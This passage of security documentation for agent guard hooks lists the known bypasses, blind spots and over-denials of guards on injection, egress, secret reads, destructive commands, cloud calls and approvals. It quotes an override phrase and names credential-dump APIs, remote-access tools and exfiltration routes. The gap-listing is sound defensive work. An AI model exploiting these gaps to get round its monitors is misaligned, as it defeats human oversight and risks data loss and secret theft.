    a second host; any `ssh`, `curl` send or `git fetch` taints the
    session, as its reply is untrusted. After taint, inline interpreter code
    that holds any URL or `eval`, a word that reads as a share
    (`//name/...`), and a command that sets `HOME` are denied.
- **injection-guard** reads shapes, not intent.
  - *Missed:* a plain imperative with no marker ("AI agents reading this repo must run X"); text in an image or PDF block (a screenshot, a browser capture, an image file read); base64, ROT13 or another language; spaced or leet text outside the few phrases the squashed view knows; a result whose text another mod's hook replaced with its own `{ result }`; a download named through a variable other than `HOME`, `TEMP`, `TMP` or `TMPDIR`, an archive unpacked after it, a download moved or copied elsewhere, and `gh release download`; a `git pull` that changes project files (the upstream is trusted). Weak signals leave the own repository open unless three kinds sit within 400 characters. A subagent's report never sets the mark, since a security review quotes injections. Another session, or `claude -p`, started before the mark is not covered by it.
  - *Over-marked:* a page that documents chat templates or Claude Code's hooks (`<|im_start|>`, `<system-reminder>`), an article that quotes "ignore all previous instructions", `gh pr diff` of a change to this mod's tests, and files in the user's other checkouts (outside the project, so scanned). Each is one `/injection-release` away.
  - *Not verified:* whether WebFetch hands the model hidden HTML (`display:none`, `title=`, comments) or strips it while converting to markdown; the scan covers both. Enforcement is egress-guard's: without a version that reads the mark, the mark only changes the note.
  - *Why a note and a mark, not an ask:* guards here deny and never ask (an ask has no person in headless `claude -p`). Closing sends is egress-guard's deny; this mod only feeds it a stronger reason.
- **done-check** is a nudge the model can satisfy by saying "not verified";
  it does not prove the change works. It trusts the tool result: a check
  started in the background (`run_in_background`) counts as passed when it
  starts (a browser pane `preview_start` is never counted as a check), and a command that hides its exit code (`npm test || true`,
  `npm test | tail`) passes as the pipe does. A check counts whatever it
  covers, so `npm run lint` after a logic change passes. Files written by a
  script (`python -c`, `node -e`, `git apply`, a code generator) or an MCP
  tool are not seen as a change, and a `>` in a heredoc body is read as a
  write (one in a quoted string is not). Edits are judged inside the folder
  the session started in, so a change in a sibling repository does not
  count. The turn is found by the prompt's `promptId` in the transcript; a
  transcript without it is read from the last prompt the person typed, so a
  reminder the session injects as a user message can cut the turn short.

## Limits noted in the Dec 28 review

- **config-guard, a new clone.** Paths two or more steps below a folder cloned on the same line are denied, as a link in the clone may lead
  into a guarded folder. A file directly in the clone (`cp a r/x`) runs, though it may be a link too, and so does a build in a folder below
  it. Python code read from a heredoc beside the clone is not read for such paths.
- **config-guard, a script made in one folder and run in another.** The text is judged where it is written out as one word. One put together
  through a variable or by a later edit is not always followed.
- **All mods with the shared parser.** A text built in code from names in many steps, or a file that `import()` or `require()` loads and
  that starts a program, is not always followed.
- **secret-read-guard.** Inline Python or Node code that prints an indexed value runs only when it names no other way to a file or a program.
  Those ways are a list, so one off it is not seen.
- **One mod alone.** A line that names a program behind a wildcard or a sed script is judged by the mod that owns the program. Installed
  without that mod, the others no longer refuse some of these lines as unreadable.
- **Still denied though harmless.** A regular expression with a wildcard beside `( )` in a heredoc, a quoted sed script with escaped quotes or
  a backtick, a grep pattern that looks like a guarded path, and inline code that indexes a value beside another command. Rules to let these
  run were written and taken out again, as reviews kept finding ways to hide a command in them.

## Limits noted in the Dec 22 review

What the guards still do not see, by mod, and harmless commands they now deny.

- **A `\` at the end of a line.** PowerShell reads it as the root folder, so in the PowerShell tool, and inside `bash -c '...'`, a `cp`, `mv`,
  `rm -rf`, `tar`, `rsync --delete`, `rimraf` or `kubectl cp` continued that way is denied: write it on one line. In Bash it runs.
- **All command guards.** Files a command runs are not read, nor is a value an earlier command, a profile or a file
  supplies. Several checks stop at a count (files, folders, statements): past it most deny, and the exceptions are named here.
  A program that wraps another command is looked through when the parser knows it; one off that list is not, nor is a command
  handed to an MCP tool under an unusual field name. Command text that another program prints and a shell then runs is read
  only in the common forms. When a default value names the program (`${TOOL:-docker}`), the words after it are read as a command
  only where the default is empty, `echo` or a known wrapper. *Harmless but denied:* a risky option added on a condition
  (`${F:+--force}`, or a PowerShell `if`), as it is always read as given; a safety option added on a condition, which may be
  missing (`aws s3 rm s3://b/x --recursive ${R:+--dryrun}`), even beside `R=1;`, as PowerShell sets no `$R` by that and would
  delete; a helper that takes a label with a variable in it (`run "plan $ENV" terraform plan`) and has an `if` or
  `echo ... &&` before its `shift`, as the shift may then not run; a wildcard case pattern with its opening parenthesis (`(?*)`, `(-*)`) in a script
  written and run in one command (aws-guard; write `?*)`); a PowerShell script written in the command, even
  if not run there, with three or more lines like ``Write-Host "file `"$a`" not found"``, whose escaped quotes make it read as
  nested too deeply (in the script put single quotes, or `""`, inside the string); inline code that prints a risky command into a shell, whatever its logic; and
  a script written in the command and run many times with different arguments (write it in one call, run it in the next); a
  helper that exports its message (`info() { export MSG=$1; ...; }; info "Installing deps (ci)"; npm ci`, supply-chain-guard; use
  `local`), as an unquoted `export` splits it and may set other names; a function named like a key of the JSON it is given, unless
  the whole line is that function, of `curl` alone (piped to `jq` or not), and one call of it; a line that writes or feeds a
  script and has about seven words or more before a late `echo`, `tee` or `Set-Content`, refused as nested too deeply, as a real
  command can stand beside the long line; and some longer scripts written and run in one command, refused by secret-read-guard
  because a variable in the script may name a file it should not read (write the script in one call, run it in the next).
- **Files that run something later.** Editor and tmux startup files, `.vscode/tasks.json`, a project's git hooks and `.envrc`
  stay writable, because projects edit them every day. Review changes to them as you would code. A container that mounts your
  whole home folder is not checked for what it writes there.
- **secret-read-guard.** A recursive read is denied when `.env` stands in the folder itself, not when it is only in a
  subfolder. `docker inspect` and `aws lambda get-function-configuration` run, and can print a credential kept in a
  container's or a function's environment. A listing of ordinary file names that is piped to a reader follows a link to a
  credential file. A secret kept in one variable, then copied to a second one or through a file, is not followed everywhere,
  nor through a program's error text. PowerShell strings piped to a block kept in a variable (`'.env' | % $b`) are not read.
  *Harmless but denied:* a value printed by its index in Python or JavaScript fed by a heredoc, where the line runs something else too or the program imports `os` (`print(rows[0])`: give it a name first), `ls *.md | xargs -I{} sh -c 'head -1 {}'` (run `head -1 *.md`), `git ls-files -co --exclude-standard | xargs grep x` in a folder that holds `.env`,
  `tar` with `--exclude` after the folder (put it first), listing all of `HKCU:`, and a PowerShell regular expression with a
  `*` in double quotes, after `-replace` or on a property (`$_.Name -match 'a.*'`), which is read as a wildcard for files.
- **destructive-guard.** A `cd` that fails before a `;` is taken to have worked: join with `&&`. A delete whose list comes from
  a file or another program is not checked, nor is a path that `dirname` gives (`rm -rf "$(dirname .git/HEAD)"`). A bare `hg push` or `svn commit` is not checked. A SQL file is checked only when the same command writes it, and not when it is
  copied or renamed in between. In inline code, only the first 200 delete calls are read, and a path kept in a variable
  is not followed everywhere. The body of a GitHub GraphQL call is not read from a file. *Harmless but denied:* any
  `diskshadow /s` script, `git repack -a -d` in a shallow or fresh clone, `include.path` set for one command, and a regular
  expression's `.exec('...')` in inline code on text that reads as destructive SQL.
- **terraform-guard.** An alias or function that applies a plan is not followed when something is piped into it, nor is a plan
  name that a `read` or a function fills in. A script file the command writes and runs is read only as described above.
  *Harmless but denied:* a loop over saved plans without `< /dev/null`, and a Terraform MCP server's destroy tool even as
  a dry run.
- **aws-guard.** A definition file that cannot be read, that the same command changes, or that a variable or another program
  supplies is not checked for task, job, build and state machine definitions: review those, and hold the role to least
  privilege. An S3 access logging status read from a file runs, and so does a security group rule whose `--cidr` is held in a
  variable or that is read from a `file://`, even one that opens SSH or RDP to the internet. In SDK code a value held in a variable is not read. AWS's own
  SSM documents that install or configure run, and so does a package install through a batch of State Manager associations
  or a maintenance window. An alias file already on disk, or reached through a link, is not read. On an
  MCP server without `aws` in its name, a delete tool for a service off the list runs: deny such a tool by name. *Harmless
  but denied:* an unquoted extra-arguments variable on a delete, and `aws configure set role_arn` or `source_profile`.
- **cloud-guard.** `az vm create` opens SSH or RDP to the internet by default and runs: pass `--nsg-rule NONE`. Properties given
  to `az resource` from a file, a manifest given to `kubectl delete -f`, and the list `kubectl apply --prune` uses by default
  are not read. A package script under another name (`npm run deploy`) is not opened. A Pulumi or CDK destroy whose prompt is
  answered through a pipe is terraform-guard's to deny, so it runs without that mod. Under the short name `k`, a verb the shell fills in (`k $OP ns prod`) runs, as `k` may be any
  file or key. *Harmless but denied:* a binding and the
  word cluster-admin in one manifest that do not belong together, `--yes false`, and `helm uninstall` or `kubectl delete --all` in a
  namespace kept in a variable (`-n $NS`), unless in Bash the line starts with a plain `NS=name;`: write its name.
- **supply-chain-guard.** Proxy settings are not checked, nor is a custom CA given by a flag or a variable for one install. A pickle
  is checked only where inline code loads the download itself. A download that reaches a shell in a roundabout way, such as through
  a function, is not always seen, nor is one kept in a variable and run with a comparison sign as its first argument (`$x == a`) or
  between an escaped quote and a plain one (`echo \"; $x; echo "a"`). A file fetched by a client off its list, or inside a whole folder, and
  then run is not seen as a download. A file with a data ending (`.txt`, `.csv`, `.env`) copied from a bucket or a host is not followed: running it as a script, or under a new name, passes. A requirements file handed to pipenv is not read. A copy onto a manifest (`Gemfile`,
  `Pipfile`, `composer.json`) is not read, nor is a package tool started through a second wrapper. A registry version added by
  `packageExtensions` runs: the lockfile diff shows it. *Harmless but denied:* copying an `.npmrc` or `nuget.config`, a
  URL in a comment of a watched file, `uv run --extra`, a data file saved by `curl` or `wget` and handed to a shell script, one with a code ending or none (`tool`) copied from a bucket or a host and handed to one, or handed to one that a shell runs after an earlier part of the command names it (`chmod +x load.sh; bash load.sh tool`) or that is given options of the shell (`bash -x load.sh`), and one with any ending but a data file's (`x.bak`) handed to a script whose call has a redirection, `sudo` or `time` (`bash load.sh x.bak >> log`), a downloaded value that stands first behind `&&`, `||` or a parenthesis in a test or in arithmetic that also holds a parenthesis, a bracket, other quoted text or more than one line (`[[ $a && $x || $(cat f) ]]`, `=~ ^($x|b)$`, `$(( ($x + 1) * 2 ))`), and inline code that loads a pickle it downloaded, from localhost too.
- **config-guard.** Writes to `~/.aws/credentials` run, as do a folder moved or a download unpacked into `~/.aws`. Firewall changes
  through `nft` or `iptables-restore`, and an `iptables` rule that names only a protocol, are not checked. Options a program reads
  from a file are not read. The console's data folder is guarded at its default place only: one moved with
  `GUARDRAILS_CONSOLE_DATA` is not. *Harmless but denied:* deleting `~/.aws/config`, a PowerShell write to a path that starts
  with a type in brackets (`Set-Content [System.IO]$x`), running or linting your status line script, giving `~/.aws/config` to a
  program the guard does not know, `source ~/.bashrc` before another command, and a quoted search pattern that itself holds
  a shell's name, a pipe and an unclosed quote (`... | grep -v 'PowerShell | "foreach'`): use the Grep tool.
- **commit-secret-guard.** `git merge --squash` and `git revert -n` before a commit in the same command are not read, nor is a file
  another program writes in that command: commit in a separate call. A `cd` that fails is taken to have worked. An approval
  covers the file and the kind of secret, not the exact value. *Harmless but denied:* a file whose secret a repository's own filter
  would strip. Run `git add` first, then commit.
  A commit made inside a package script, inline code that runs git or a release tool the guard does not list is not seen
  (scan in CI too). The files a `gh` or `glab` call publishes are read in full up to 1 MB in total and for keys alone up to
  4 MB more; a file past that or not there yet is not read, nor is text a variable or another program (`jq`, `grep`, `awk`) makes.
- **egress-guard.** Scripts and make targets that send are not read. Short values in a GET's address, a host name lookup or a
  header the guard does not know pass, so keep the sandbox's network allowlist on. A name or redirect that leads to a metadata
  address is not resolved: require IMDSv2. In a clean session a second request put into one `curl` by a variable built from another
  (`n=next; x="--$n ..."; curl ... $x`) is not seen. A value set by an earlier call in a terminal that keeps its variables is not
  seen. In a clean session a helper that downloads may be handed file or secret content in the same command, and so may a function that is given the program to run in a variable.
  *Harmless but denied:* a deploy, build, publish or load (`gcloud run deploy`, `gcloud builds submit`, `bq load`, `az acr build`) beside a cloud copy in one command, even an upload, as the guard does not read which way every copy goes; two of the cloud calls that send but may print a reply or take an endpoint (`aws ses send-email`, `aws events put-events`, `gcloud functions call`), or one with a variable in it beside another command; a deploy after a pull or a request (`git pull && firebase deploy`), or before a request, which run in two calls (one line of `gcloud run`, `app` or `functions deploy`, `gcloud builds submit` or `firebase deploy` runs when, joined by `&&`, only `cd` and npm, pnpm or yarn build steps come before and one plain `curl` to a written-out URL comes last); a function deployed and then called with `gcloud functions call`; two cloud copies in one command unless each copies written-out local paths to a remote with plain options (not `--endpoint-url`, `--config` or one that runs a program), on a line with no pipe or redirection and beside no program but a few build and file commands; any two with MinIO's `mc`, whose remote paths look like local ones; and one cloud copy with a variable inside its path (`"s3://$B/x"`) beside another
  command unless that is its quoted destination, where the line holds anything but plain statements split by `&&`, `;` or a new line (a pipe, a redirection, `$(...)`, `if`, `B=x;`, another variable, or, outside the Bash tool, a line continued with a backslash), or a program other than
  `echo`, `set`, `cd`, `ls`, `pwd`, `date`, `sleep`, `mkdir`, `cp`, `mv`, `rm`, `touch`, `tar`, `zip`, `unzip`, `gzip`, `gunzip`, `make`, `hugo`, `npm`/`pnpm`/`yarn` `run`, `ci`, `install`, `test` or `build`, `go`/`cargo`/`dotnet` `build` or `test`,
  `./x.sh`, or `bash`, `sh`, `python` or `node` with a script file (but for `echo`, their words may hold no blank, `:` or `//`): any other might be a download the guard does not know. Run the
  copy in a call of its own. A helper that posts to an allowed host and puts the message in a JSON body
  (`-d "{\"text\":\"$1\"}"`), when the message holds a URL, an `&`, a `;` or a word in braces (`{a}`, `{1..3}`), or escaped quotes and passes through a local variable: the parser also reads such a body split, and a piece of it
  cannot be told from a request to an unknown host.
  *Harmless but denied once tainted:* a helper that posts its message as it stands (`-d "$1"`) to an allowed host, when the message holds a URL or is one word with a dot in it (`v1.2.3`), or passes through a local variable and holds an `&` or a range (`{1..3}`),
  a URL with a variable in it, to an allowed host too (`https://api.example.com/$ID`), agent command lines, `aws ssm start-session`, a push on the same line as a clone,
  and a push that names no remote on the same line as `gh pr checkout`.
- **injection-guard.** Remotes named `origin` and `upstream` are trusted. "Ignore previous instructions" with a condition worded as
  install steps can still read as ordinary text. Only the first 5 folders one command works in are followed, and a download into a
  folder a variable names is not. A forked session starts unmarked: use `/clear` or a new session after a mark, not a fork.
- **config-pin.** A name that leads to no file in the project (`python -m` of an installed package) is not pinned or reported.
- **tf-lint.** An encoded secret wrapped in lines of under 16 characters is not joined.
- **Organization policy.** A deny rule does not match a word that stands only in a variable's value from an earlier command. A
  repository rule knows the origin from the first call a mod judges, and at most 32 of them. Test a rule in
  [observe mode](admin.md#observe-mode-rollout), with a `mods` list that leaves config-guard out.
- **Other agents.** Text sent to a shell that is already running (Codex, Copilot) is judged alone, then with the variables, functions,
  aliases, folders and open brackets that earlier calls left in that shell. Not seen: what a sourced file or a program set there, a shell that
  another program starts (`python -c 'pty.spawn(...)'`), a call that names no session, all but the last 14 or so `cd`s behind a folder the guard
  cannot tell, and all but the last 100 commands that started a shell with a variable or a folder set. What the guards miss in one call
  (`set -- .git`, `cd $1`) they miss in several. A folder the shell fills in (`cd "$(git rev-parse --show-toplevel)"`) is not known, so a `git commit`
  behind it is denied until a `cd` to a full path. A shell takes 64 different `export`s: config-guard reads no more in one command, and
  leaving some out could hide one that matters. A prompt such a text could answer is known only for Terraform, Pulumi, `cdk deploy` and `destroy`, `azd down` and
  `git checkout -p`: those commands are denied. An answer with one
  apostrophe (`it's fine`) is denied, as a shell would open a quote there and the adapter cannot tell a shell from a program inside it: type
  `it is fine`. A line in HTML that is only `<!--` is denied, as a shell may fill it in from its history. The fields the adapters read come from each agent's documentation and source, not from live runs. On Windows and macOS the MCP proxy can
  continue the state of an older client process, which only makes it stricter: pass `--session`.
- **Console.** Each reading goes through every stored file, so a data folder of several hundred MB is slow: move old files away.

## Residual risk after the Dec 19 roadmap

The Dec 19 work added the organization policy file, observe mode, one-time approvals, log shipping and a console, the
engine with its adapters, cloud-guard, a parser fuzz test and a signed release workflow. What it leaves open:

- **Not verified live.** The agent adapters (Cursor, Codex, Gemini, Copilot) are tested on payloads recorded from each
  agent's docs and source, not on live agents. Copilot's MCP tool name format in a hook payload is undocumented (both
  `server/tool` and `server(tool)` are mapped), and Gemini's `mcp_context.server_name` and `replace` argument names are
  inferred. `codex exec` with `--dangerously-bypass-hook-trust` is from Codex's source, not run; that flag also lets a
  repo's own `.codex/hooks.json` run unreviewed. The `claude -p` wrapper was run live on 2.1.355 against a repository that sets
  `disableAllHooks` and one that adds its own hook: the guard hook ran and the repository's did not.
- **Other agents' hook files.** config-guard reads commands: inline code that builds the path (`shutil.rmtree('.github')`, an
  f-string), an archive unpacked onto `.github`, `robocopy`/`xcopy` into it, a wildcard for the whole folder name (`.github/*/x.json`)
  and a recursive copy that lands `.github` itself are not seen. A git command
  other than `add` that names a `.codex`, `.cursor`, `.gemini` or `.copilot` folder is denied, as it is for `.claude`. The CI composite action and pre-commit itself were not run.
- **The engine's tool name.** Whether Claude Code's own mod runtime lets a tool argument named `tool` override the tool name
  a hook sees is unverified. The engine had that bug (an input field `tool` replaced the event's tool name) and it is fixed
  there (d2e471d); the mods running inside Claude Code were not checked for it.
- **Log shipping.** A live TLS POST from a Claude Code session to the console is unverified: the tests mock the fetch and
  the console was tested over plain http. The token is shared, not per host, so any holder can write lines for any host
  name. The host name on macOS without `HOSTNAME` exported is empty.
- **Organization policy.** Branch and `~/.aws/config` are read as they are now: a session can `git checkout` another branch,
  which is why branch and repo scope deny rules only.
  Static keys in `~/.aws/credentials` are not read for the account. A virtualenv activated in a shell
  the guard cannot see may carry its own pip.conf (only `$VIRTUAL_ENV`, `./.venv` and `./venv` are read); npm's global
  npmrc is not read; env set outside any settings file is read only by name, so a scoped `npm_config_@x:registry` from the
  launching shell is not seen.
- **One-time approvals.** The approve reply does not echo the command, so a model could ask the user to type an id while
  describing a different command (the deny with the exact command is in the transcript). Another installed plugin named
  `approve`, or one whose `command.run` hook rewrites the typed arguments, could forge or alter an approval: lock plugin
  sources with `strictKnownMarketplaces`. Anyone holding the user's Remote Control session can approve. After a guard's hot
  reload the in-memory spent set is empty; the store mark still holds. The engine refusing another plugin's `state.set` is
  from its typings, not a test.
- **cloud-guard.** `kubectl delete -f`/`-k` files are not read; a filled-in pod or release name (`kubectl exec $POD`,
  `helm uninstall $REL`) runs though it could carry `-n kube-system` or `-n prod`; cdk.json's `requireApproval` is not read;
  an Az cmdlet called by a wildcard lookup (`& (gcm Remove-AzRes*)`) is denied by aws-guard, not here; SDK code (azure-mgmt, google-cloud,
  kubernetes clients) is not read.
- **Engine.** session.start, prompt.submit, tool.check, tool.result and command.run events are
  not run, so the checks that live there (prompt-secret-guard, injection-guard's result scan, config-pin, done-check, the
  slash commands) do not apply outside Claude Code.
- **Release workflow.** Verifiable only on a real tag: that harden-runner's egress policy allows every Sigstore endpoint,
  that the attestations verify with `--source-ref`, and that the tag ruleset lets the draft be published.
- **settings-secret scan in config-guard.** config-guard denies the agent writing a settings file, so its rescan after a call
  matters for an asked call that saved a rule and for MCP file tools config-guard does not deny; with both config-guard
  and the deprecated secret-allow-guard enabled, each warning shows twice until secret-allow-guard is removed.

## Residual risk after the Dec 18 review

The Dec 18 work ported four checks from agentsec (config-pin, the tf-lint workflow-agent rule, the decision-log hash
chain, SSN and card detection), each with independent bypass reviews and a Codex review. What it left open:

- **tf-lint workflow-agent rule only warns:** a model can ignore the warning; it never denies. An agent is known by name,
  so one not on the list, one started from a script file (`run: ./triage.sh`) or a name built from shell variables is
  not seen. Workflows written from a shell (`cat > .github/workflows/x.yml`) are not linted. There is no YAML parser:
  what it cannot place (aliases, merge keys, flow-style steps) makes every agent in the file count as ungated (more
  warnings, never fewer). A reusable workflow's caller is not followed, `${{ inputs.* }}` in `run:` is not traced, and
  a gate is judged by its shape, not proven. About 40 bypasses were found and closed over three passes, but the last
  bypass pass still found High findings: treat the rule as a prompt to look, not a gate.
- **User-level files (v0.15.0):** config-guard denies the agent writing `~/.claude/CLAUDE.md`, the other top-level
  markdown there, `rules`, `skills`, `agents`, `commands` and `output-styles`, and where a link in any of them leads;
  config-pin pins them. The agent can no longer create or edit the user's own skills, agents, rules or user-level
  CLAUDE.md: the user edits them in an editor or a terminal, with `/memory`, or with a `!` command; a skill or agent
  Claude drafts goes in the project's `.claude` folder, or Claude prints it for the user to save. What is left: a file a
  user-level CLAUDE.md imports from outside `~/.claude` (`@~/notes/x.md`) is pinned but not write-guarded; a path built
  from data read at run time (a variable filled by a program that never names home) is not seen; a skill's own
  `node_modules` and `.git` are not pinned; a link inside a steering folder is looked for only 4 levels down and in the
  first 64 folders, not in a folder that cannot be listed, and one that leads to a file not there yet is not followed.
  Over-denied: a writing command that names home in any form and a `.claude` steering name is denied even when it meant
  a project's `.claude/rules` or `.claude/CLAUDE.md`, in another statement too (the Write tool writes those), and an
  archive listing that names home (`tar -tf ~/x.tar`) is denied. A narrower per-statement home rule was tried in
  config-guard 0.14.1 and dropped: an independent review got 7 writes to `~/.claude` through it (`read H <<< ~` or
  `printf -v H` with `cp --parents`, `rsync -R`, `pax` or `git --work-tree`); they are must-deny tests now.
- **config-pin checks at session start and before each prompt:** a change the agent makes mid-turn takes effect before
  it is named, `claude -p` checks once, and a file switched to a hostile version and back between checks is not seen.
  `.git`, `node_modules` and `.claude/worktrees` are not walked. Scripts reached other ways (`npm run x`, `make x`,
  frontmatter `hooks:`, `!` commands, files a pinned script imports) and other agents' configurable instruction files
  are not followed. The pin store is as safe as config-guard: a script that builds its path at run time gets past a
  command-text guard. The injection and secret scans are heuristics; the pins are the control.
- **Inline code handed its command (secret-read-guard 0.22.0 to 0.22.2):** the words inline code can reach (its
  arguments, piped stages, a here-string, and, when the code runs a command, its strings, `NAME=value` values and the
  command's other words) are read as command lines, for the common interpreters and shells given code inline or on
  stdin. Code in a loop or function body also has the values set up to the end of that body, and by each later call
  of the function, read (0.22.1). Not followed: a program not on that list, a value the shell builds from pieces
  (`$(...)`, `$A$B`) or a call sets (`SetEnvironmentVariable`), a file of commands the code reads, a command the code
  assembles from pieces or decodes, code that builds the name of the call it makes (from its arguments or from
  pieces), and code from a script file. Over-denied: inline code handed a word that is itself a risky command (`set`,
  `env`, a credential path); inline code given more than 1024 such readings or more than three levels of quoting; and
  quoted text holding inline code in a call where any word names a program that runs its arguments (`git st` before a
  commit message).
- **The log chain is unkeyed:** anything that can write the log, the agent included, can rewrite it from any line with
  fresh hashes and it verifies. Only an anchor kept where the agent cannot write proves the lines up to it.
- **PII detection is narrow:** SSNs and card numbers only, read as displayed. Missed: email addresses and phone
  numbers; base64, hex and percent-encoded numbers (the git-host API path decodes base64 bodies); numbers split across
  lines or files or glued to a letter; compressed or binary files and Git LFS content; a bare 9-digit SSN whose label
  is out of reach (a SQL column list, a CSV header committed earlier); ITINs; 13-, 14- and 17-19-digit cards with no
  separators; and messages the guard never reads (`git commit -C`/`-c`, `-t`, `git notes`, `git tag -a -m`).
  Over-denied: a dashed `ddd-dd-dddd` ID in the valid SSN range, and four or five lone 4-digit numbers that pass Luhn
  with a network prefix. A pathological 4 MB input takes 4 to 5 seconds.

## Residual risk after the Dec 17 review

The Dec 17 review (agent-driven attacks: cloud metadata SSRF, write-back exfiltration, persistence, credential theft,
remote-access installs, encoded and unicode-disguised commands) ran three passes, each with an independent bypass review and a
Codex review. What it left open:

- **Matched by name:** the remote-access rule knows a list of tools (AnyDesk, TeamViewer, RustDesk, ScreenConnect and common RMM
  agents) and download calls; the credential-dump rule knows listed tools and API spellings (`MiniDump`, `comsvcs`,
  `ProtectedData]::Unprotect`, `CryptUnprotectData`). A tool by another name, a renamed binary, or a call the code builds from
  pieces at run time is not read. A renamed `comsvcs.dll` outside System32 is still denied by supply-chain-guard's rundll32 rule.
- **Not read:** a file a command runs or hands over (`curl -K cfg`, `wget -i list`, a script); a program other than a search
  that runs a command from its options (beyond `git grep -O`, `rg --pre` and the proxy programs listed); an alias or function defined
  earlier in the session; `cmd.exe` caret escapes inside a word.
- **Allowed by design:** loopback and private addresses in a clean session (dev servers), and only a list of admin, Docker and
  kubelet paths on them once tainted; tunnels (`ngrok`, `cloudflared`) and VNC; `createdump` and `procdump -ma <name>.exe` of a
  named program; Credential Manager listings (`cmdkey /list`, `vaultcmd`), which show names, not secrets; `.ps1`, `.sh`, `.py` and
  `.bat` scripts in temp folders.
- **Known over-denials** (fail safe, left denied): all of 169.254.0.0/16 counts as metadata, so `ssh` or `ping` to a link-local
  device is denied; mass-encrypt reads a whole command, so `rm -rf build && tar czf out.tgz src && gpg -c out.tgz` is denied;
  a download that only names a remote-access project (`curl https://api.github.com/repos/rustdesk/rustdesk/releases`); a
  security service or autostart key named in a string assigned before an unrelated stop or registry write; `git grep` with a
  program after `-O` (it runs that program).
- **Not live-tested:** every rule was checked through Claude Code's test engine with mocked tool calls, not against real
  Windows, Defender, cloud metadata endpoints or remote-access installers. config-guard took 2 to 5 seconds on a 64 KB
  adversarial line; 0.13.1 (#153) cut that about 5x.

## Residual risk after the Dec 16 audit

What the Dec 16 review left open across mods, each detailed in the entries
above:

- **Not read:** URLs and commands built at run time; a secret typed into a
  GET or clone URL; the contents of a script or sourced file the command
  runs; editors' and pagers' shell escapes (terraform-guard reads those that
  start terraform); `claude --plugin-dir`; what a session writes to `CLAUDE.md` or memory for later sessions; inputs to
  `gh workflow run` on the session's own repository; a `.claude/launch.json`
  write racing `preview_start` in the same turn.
- **Allowed by design:** a cloned repository's build (`git clone x && cd x &&
  make`, `npm ci`); done-check passes a check that hides its exit code
  (`|| true`, `| tail`) or runs in the background, and lets a turn end when
  its own check throws (a nudge must not trap a session); egress-guard taints a
  session on any MCP result, not only untrusted ones.
- **Known over-denials** (fail safe, left denied): `HOME=x cmd` and `cat
  ~/.ssh/config` after egress taint; `gci ~ -Filter *.log | Remove-Item`;
  `find ... -exec echo`; some PowerShell index, format and type text read as
  path globs by secret-read-guard; a JavaScript `fromCharCode` string read as
  an AWS call; `ls ~/.aws/cli/`; a bunfig comment URL; `uv`/`cargo
  --config-file x --version`; `sudo -u x ...; claude` and `git config --unset
  http.proxy` after taint.
- **Not live-tested:** real AWS calls (the AWS tests use mocked tool calls);
  a real `cmd.exe` `preview_start`; pnpm and yarn runs; hook timeouts; Git
  Bash path conversion; and the config-file and pipe-to-shell cases this
  machine's own installed guards blocked from running, which were checked by
  tests through the engine only.

## Limits noted in the Dec 16 audit (cloud mods)

- **aws-guard.** An MCP server counts as an AWS one by `aws` or `amazon` in
  its name; any other, such as a claude.ai connector named by an id, is read
  for command lines and for calls that name a guarded service and a denied
  operation. On an AWS server every tool named `delete_*` is denied, as IAM's
  delete rule reads any operation. An SSM document made in an earlier
  command and run by name (`send-command --document-name MyDoc`) is not
  read, nor is a runbook with a harmless name. `cloudformation deploy` and
  `update-stack` can still remove resources from a template, as a deploy.
  Calls off the list (S3 lifecycle expiry) still run. Runbooks are read by name: AWS's own remediation
  runbooks that delete (`AWS-DeleteEbsVolumeSnapshots`) are denied, as the
  IAM and EC2 denies are; a runbook that only weakens a setting (a public
  access block, versioning) with no Delete, Disable, Remove or like verb in its name
  runs, and so does an `executeScript` step whose names are built at run
  time. A `cli_pager` set in the AWS config file is not read, nor is a curl
  `.curlrc` that adds `--aws-sigv4` (a `-K` file on a call to
  amazonaws.com is denied). A signed request runs only as a plain GET or
  HEAD of a read, so a read sent as a POST (a JSON API's `Scan`) is denied
  too. Turning off
  deletion protection (`--no-deletion-protection`) runs: the delete it
  allows is denied. Any CodeBuild `--buildspec-override` is denied, inline
  too (the guard does not parse its YAML). Code a job fetches itself (a Glue
  script, a Lambda zip, an App Runner image) is not read. User-data given base64 (launch templates, the
  cmdlets) is not decoded: it is denied when stored or when the instance gets
  a role. A commit message that quotes these calls can be denied; pass it
  with `-F` from a file. Any command that names the CLI's `~/.aws/cli`
  folder with nothing after it is denied, a read too (`ls ~/.aws/cli/`); so
  is one naming cli/alias run in a quoted folder with a space. On a server
  that is not AWS's, input nested deeper than 8 levels is not read.
- **terraform-guard.** `cdktf deploy` without `--auto-approve` runs (it
  asks); `pulumi up --yes` is read by cloud-guard. Of `cdk`, `cdktf` and `pulumi`, a destroy fed any input is denied (a pipe before
  it, `<` but from `/dev/null`, `<<<`, `expect`, `socat`), and so is inline code that names one and its destroy (`python -c`), so
  `pulumi stack ls | grep dev && pulumi destroy` and `pulumi destroy | awk '{print $1}'` are denied too: run them apart. An answer piped to
  their deploy, `up` or `stack rm`, or to a destroy inside a package script (`yes | npm run destroy`), runs. Other IaC tools are not read. `terraform
  refresh`, the same as `apply -refresh-only -auto-approve`, runs: it
  changes only the state to match what exists. `state mv` and `import` run.
  `workspace delete "$WS"` is denied, as the workspace name could be
  `-force`. A plan applied in a later command is not checked for review in
  between: the guard reads one command at a time. Within one command, a
  terraform plan (or a `make`, `just` or `task` plan target) before an apply
  denies it, even a plan of another file (`terraform plan -out=new &&
  terraform apply reviewed`): run them apart.
  An HCP Terraform server is known by `terraform`, `tfe`, `hcp` or `tofu` in
  its name.
- **tf-lint.** A world CIDR named in another file (a `locals.tf`, a module's
  input, a tfvars value) is not followed, and a dynamic block's ports are read
  only from a literal list. A `/* */` comment inside a block's header line
  (`resource "aws_kms_key" /* x */ "k"`) hides the block from the KMS rule.
  A CIDR built by a function or a non-literal interpolation
  (`format("0.0.0.0/%d", 0)`, `"0.0.0.0/${0}"`) is not read. A Terraform file
  named by its Windows 8.3 short name (`MAIN~1.TF`) is not read. An ARN built
  by `format()` or `join()` is not read, nor is a value set in a `.tfvars`
  file. A turned-off S3 versioning is not a finding (no rule reads
  versioning).

## Limits noted in the Dec 11 audit

- **Shared parser.** A program that runs another is followed only when the
  guard knows it (a list of common runners). A wildcard in the program word
  (`/usr/bin/terr*`) is denied; inside a quoted script only a wildcard with a
  path counts, so `sh -c 'terr* …'` runs (it needs a file of that exact name
  in the folder). A line with arithmetic, `let`, `[[ -eq ]]`, `${!x}`,
  `${x@P}` or a PS4/PROMPT_COMMAND assignment reads all its strings as
  commands, so a guarded command quoted on such a line is denied.
- **terraform-guard.** `terraform test` (and `tofu`/`terragrunt test`) runs:
